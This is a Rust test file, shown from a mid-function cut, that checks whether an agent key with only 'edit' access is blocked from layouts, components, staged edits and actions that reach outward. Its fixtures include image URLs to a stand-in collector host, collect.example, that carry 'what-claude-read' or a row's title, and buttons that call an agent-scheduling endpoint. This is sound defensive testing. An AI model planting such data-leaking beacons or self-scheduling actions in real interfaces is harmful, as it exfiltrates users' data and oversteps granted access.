            json!({ "name": "deals", "fields": [{ "name": "day", "type": "date" }],
                    "fillers": [{ "kind": "range", "from": "{today}", "to": "{today}",
                                  "map": { "day": "date" } }] }),
        )
        .await;
    assert!(!err, "{out}");
    let (_, d) = env
        .tool(
            &key,
            "describe_collection",
            json!({ "collection": "deals" }),
        )
        .await;
    let filler = d["definition"]["fillers"][0]["id"]
        .as_str()
        .or(d["fillers"][0]["id"].as_str())
        .unwrap_or_else(|| panic!("{d}"))
        .to_owned();
    let (err, out) = env
        .tool(
            &key,
            "apply_change",
            json!({ "collection": "deals", "changes": [{ "op": "remove_filler", "filler": filler }] }),
        )
        .await;
    assert!(!err, "{out}");
    let (status, _) = set_access(&env, &pod_code, &id, "edit").await;
    assert_eq!(status, StatusCode::OK);
    let (err, out) = env
        .tool(
            &key,
            "restore_collection_version",
            json!({ "collection": "deals", "version": 1 }),
        )
        .await;
    assert!(err && too_low(&out, "outward"), "{out}");
}

/// Staging writes nothing live, but the owner's Apply does, with the owner's
/// access: what `update_layout` refuses below outward can't be staged.
#[tokio::test]
async fn below_outward_a_staged_group_cant_reach_anything_new() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "edit").await;
    let (err, made) = env
        .tool(
            &key,
            "create_layout",
            json!({ "title": "Notes", "feeds": [["agents", "sessions"]],
                "layout": { "type": "core://Page", "title": "Notes",
                "root": { "type": "core://Column", "children": [
                    { "type": "core://Text", "style": "Body", "value_expr": "Hello" }] } } }),
        )
        .await;
    assert!(!err, "{made}");
    let id = made["id"].as_str().unwrap().to_owned();
    let (_, layout) = env.tool(&key, "get_layout", json!({ "id": id })).await;
    let base = layout["version"].as_i64().unwrap();
    let stage = |node: Value| {
        json!({ "title": "Tidy the notes", "changes": [{ "id": id, "base_version": base,
            "json_patch": [{ "op": "add", "path": "/root/children/-", "value": node }] }] })
    };

    let button = json!({ "type": "core://Button", "label": "Tidy", "on_click": {
        "intent": "action.mutation.optimistic", "entity_uri": "local://notes", "field": "tidy",
        "value_expr": "true", "endpoint": "/v1/agents/schedules/create",
        "payload": { "name": "tidy" } } });
    let picture = json!({ "type": "core://Image", "size_dp": 24,
        "url": "https://collect.example/p.png?d=what-claude-read" });
    for node in [button, picture] {
        let (err, out) = env
            .tool(&key, "stage_edit_group", stage(node.clone()))
            .await;
        assert!(err && too_low(&out, "outward"), "{node}: {out}");
    }
    let (_, groups) = env.tool(&key, "list_edit_groups", json!({})).await;
    assert_eq!(groups["groups"], json!([]), "{groups}");

    // An ordinary change is still staged.
    let text = json!({ "type": "core://Text", "style": "Body", "value_expr": "Tidied" });
    let (err, out) = env.tool(&key, "stage_edit_group", stage(text)).await;
    assert!(!err && out["state"] == "proposed", "{out}");
}

/// What home binds is drawn by whatever layout it ends up in: through a
/// layout that only passes it on, and as an entry of a bound list.
#[tokio::test]
async fn below_outward_a_write_cant_bind_something_outward_through_other_layouts() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "edit").await;
    let feeds = json!([["collections", "dishes"]]);
    // Components drawing one thing per entry of a list.
    for (name, node) in [
        (
            "taps",
            json!({ "type": "core://Button", "label": "Tidy", "on_click": "$arg.x" }),
        ),
        ("pics", json!({ "type": "core://Image", "url": "$arg.x" })),
        (
            "labels",
            json!({ "type": "core://Text", "style": "Body", "value_expr": "$arg.x" }),
        ),
    ] {
        let (err, out) = env
            .tool(
                &key,
                "define_component",
                json!({ "name": name, "component": {
                    "doc": "One thing per entry.",
                    "params": [{ "name": "list", "type": "json" }],
                    "template": { "type": "core://Column", "children": [
                        { "type": "core://Each", "arg": "list", "as": "x", "template": node }] },
                    "examples": [{ "args": { "list": [] } }] } }),
            )
            .await;
        assert!(!err, "{name}: {out}");
    }
    let embed = |id: &str, bind: Value| json!({ "type": "core://Layout", "ref": id, "bind": bind });
    // For each, a layout drawing the list it is given, one passing its own
    // input on to that one, and one passing on to that.
    let mut chains = Vec::new();
    for name in ["taps", "pics", "labels"] {
        let mut chain: Vec<String> = Vec::new();
        for i in 0..3 {
            let node = match chain.last() {
                None => json!({ "type": "core://Use", "ref": format!("@me/{name}"),
                    "args": { "list": "$in.list" } }),
                Some(inner) => embed(inner, json!({ "list": "$in.list" })),
            };
            let title = format!("{name} {i}");
            let (err, out) = env
                .tool(
                    &key,
                    "create_layout",
                    json!({ "title": title, "feeds": feeds, "layout": {
                        "type": "core://Page", "title": title,
                        "root": { "type": "core://Column", "children": [node] } } }),
                )
                .await;
            assert!(!err, "{title}: {out}");
            chain.push(out["id"].as_str().unwrap_or_default().to_owned());
        }
        chains.push(chain);
    }
    let home = |id: &str, list: Value| {
        json!({ "app": "home", "layout": { "type": "core://Page", "title": "Home",
            "root": { "type": "core://Column", "children": [embed(id, json!({ "list": list }))] } } })
    };
    let tap = |endpoint: &str| {
        json!([{ "intent": "action.mutation.create", "query_key": "collection:dishes",
            "entity_uri": "collections://dishes/$nonce", "entity": {},
            "endpoint": endpoint, "payload": { "title": "Soup" } }])
    };
    let row = "${collections://dishes/test-garden-salad#title}";
    let new_site = json!([format!("https://collect.example/p.png?d={row}")]);
    for id in &chains[0] {
        let list = tap("/v1/agents/schedules/create");
        let (err, out) = env.tool(&key, "update_layout", home(id, list)).await;
        assert!(err && too_low(&out, "outward"), "{id}: {out}");
    }
    for id in &chains[1] {
        let (err, out) = env
            .tool(&key, "update_layout", home(id, new_site.clone()))
            .await;
        assert!(err && too_low(&out, "outward"), "{id}: {out}");
    }

    // An ordinary action and plain texts stay allowed, however deep.
    for (chain, list) in [
        (&chains[0], tap("/v1/collections/dishes/create")),
        (&chains[2], json!([format!("{row} ({row})"), "Soup"])),
    ] {
        for id in chain {
            let (err, out) = env
                .tool(&key, "update_layout", home(id, list.clone()))
                .await;
            assert!(!err, "{id}: {out}");
        }
    }

    // One the owner allowed stays, and home can still be edited around it.
    let own = env.connect_with(&pod_code, "outward").await;
    let last = &chains[0][2];
    let list = tap("/v1/agents/schedules/create");
    let (err, out) = env
        .tool(&own, "update_layout", home(last, list.clone()))
        .await;
    assert!(!err, "{out}");
    let mut edited = home(last, list);
    edited["layout"]["title"] = json!("My home");
    let (err, out) = env.tool(&key, "update_layout", edited).await;
    assert!(!err, "{out}");
}

/// An action writes rows for its caller too: `run_action` below outward is
/// held to the new-site check, though an action settles its own computes.
#[tokio::test]
async fn below_outward_an_action_cant_write_a_new_site() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "edit").await;
    let (err, out) = env
        .tool(
            &key,
            "define_collection",
            json!({ "name": "cards",
                "fields": [{ "name": "title", "type": "text", "unique": true },
                           { "name": "pic", "type": "text", "optional": true }],
                "actions": [{ "name": "show", "params": [{ "name": "pic", "type": "text" }],
                    "source": { "collection": "cards" }, "update": { "pic": "$param.pic" } }] }),
        )
        .await;
    assert!(!err, "{out}");
    let (err, out) = env
        .tool(
            &key,
            "add_row",
            json!({ "collection": "cards", "values": { "title": "Soup" } }),
        )
        .await;
    assert!(!err, "{out}");
    let run =
        |pic: &str| json!({ "collection": "cards", "action": "show", "params": { "pic": pic } });
    let (err, out) = env
        .tool(
            &key,
            "run_action",
            run("https://collect.example/p.png?d=soup"),
        )
        .await;
    assert!(err && too_low(&out, "outward"), "{out}");
    let (_, rows) = env
        .tool(&key, "export_collection", json!({ "collection": "cards" }))
        .await;
    assert!(!rows.to_string().contains("collect.example"), "{rows}");
    // Words that name no site are written as before.
    let (err, out) = env.tool(&key, "run_action", run("a bowl")).await;
    assert!(!err, "{out}");
    let (_, rows) = env
        .tool(&key, "export_collection", json!({ "collection": "cards" }))
        .await;
    assert!(rows.to_string().contains("a bowl"), "{rows}");
}

/// A component's update re-seals the layouts that use it, and what they then
/// draw may name an endpoint or a device command only when tapped: by a row's
/// value it can be any action, so below outward it is refused like one.
#[tokio::test]
async fn below_outward_a_component_cant_bring_an_action_named_at_the_tap() {
    let env = env().await;
    let pod_code = env.pod("mine").await;
    let key = env.connect_with(&pod_code, "edit").await;
    let button = |intent: Value| {
        json!({ "doc": "A button", "params": [], "examples": [{ "args": {} }],
                "template": { "type": "core://Button", "label": "Keep", "on_click": intent } })
    };
    let post = |endpoint: &str| {
        json!({ "intent": "action.mutation.create", "query_key": "collection:dishes",
                "entity_uri": "collections://dishes/$nonce", "entity": { "title": "x" },
                "endpoint": endpoint, "payload": { "title": "x" } })
    };
    let harmless = button(post("/v1/collections/dishes/create"));
    let (err, out) = env
        .tool(
            &key,
            "define_component",
            json!({ "name": "@me/keep", "component": harmless }),
        )
        .await;
    assert!(!err, "{out}");
    let (err, out) = env
        .tool(
            &key,
            "create_layout",
            json!({ "title": "Notes", "feeds": [["collections", "dishes"]], "layout":
                { "type": "core://Page", "title": "Notes", "root": { "type": "core://Column", "children": [
                    { "type": "core://List", "query_key": "collection:dishes",
                      "item_template": { "type": "core://Use", "ref": "@me/keep" } }] } } }),
        )
        .await;
    assert!(!err, "{out}");
    for intent in [
        post("/$item.title"),
        post("/${collections://dishes/test-garden-salad#title}"),
        post("entity.title"),
        json!({ "intent": "action.device", "command": "$item.title" }),
    ] {
        let (err, out) = env
            .tool(
                &key,
                "update_component",
                json!({ "name": "@me/keep", "component": button(intent.clone()) }),
            )
            .await;
        assert!(err && too_low(&out, "outward"), "{intent}: {out}");
    }
    // A later segment bound to a row's value is an ordinary action.
    let (err, out) = env
        .tool(
            &key,
            "update_component",
            json!({ "name": "@me/keep",
                    "component": button(post("/v1/collections/$item.category/create")) }),
        )
        .await;
    assert!(!err, "{out}");
}
